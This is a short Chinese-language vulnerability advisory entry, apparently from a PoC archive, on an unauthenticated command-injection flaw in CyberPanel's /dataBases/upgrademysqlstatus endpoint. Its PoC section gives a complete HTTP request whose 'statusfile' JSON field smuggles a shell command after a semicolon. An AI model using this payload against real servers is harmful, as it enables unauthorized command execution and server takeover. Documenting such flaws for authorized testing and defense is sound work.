---
title: CyberPanel /dataBases/upgrademysqlstatus 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: cyberpanel
product: CyberPanel
published: '2024-10-29'
poc: Public
language: http
source: https://gobysec.net/updates#CyberPanel
biupoc_url: https://poc.biu.life/ti/H15HXZU7OMo1nniZ2tsofCiHTuVN0P2W0PWxCKmX8ASFf1yyIeqnzMP0jmqDsGlNc8JyrCwTOmK9GqyeqpBdEVHUSSlEeekDJK8RiyyMPcJM81eX0Wk
references: []
---

# CyberPanel /dataBases/upgrademysqlstatus 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H15HXZU7OMo1nniZ2tsofCiHTuVN0P2W0PWxCKmX8ASFf1yyIeqnzMP0jmqDsGlNc8JyrCwTOmK9GqyeqpBdEVHUSSlEeekDJK8RiyyMPcJM81eX0Wk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：CyberPanel
- **收录日期**：2024-10-29
- **PoC 状态**：Public

## 描述

CyberPanel是一个开源的Web控制面板，它提供了一个用户友好的界面，用于管理网站、电子邮件、数据库、FTP账户等。CyberPanel旨在简化网站管理任务，使非技术用户也能轻松管理自己的在线资源。/dataBases/upgrademysqlstatus接口存在命令执行漏洞，未授权的攻击者可以通过此接口执行任意命令获取服务器权限，从而造成数据泄露、服务器被接管等严重的后果。

## PoC

```http
OPTIONS /dataBases/upgrademysqlstatus HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:131.0) Gecko/20100101 Firefox/131.0
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Length: 47
Content-Type: application/json

{"statusfile": "/dev/null; echo fe74cfcd37; #"}
```

独立文件：[`pocs/2024/2024_cyberpanel-databases-upgrademysqlstatus-命令执行漏洞.http`](../../pocs/2024/2024_cyberpanel-databases-upgrademysqlstatus-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#CyberPanel
- 无
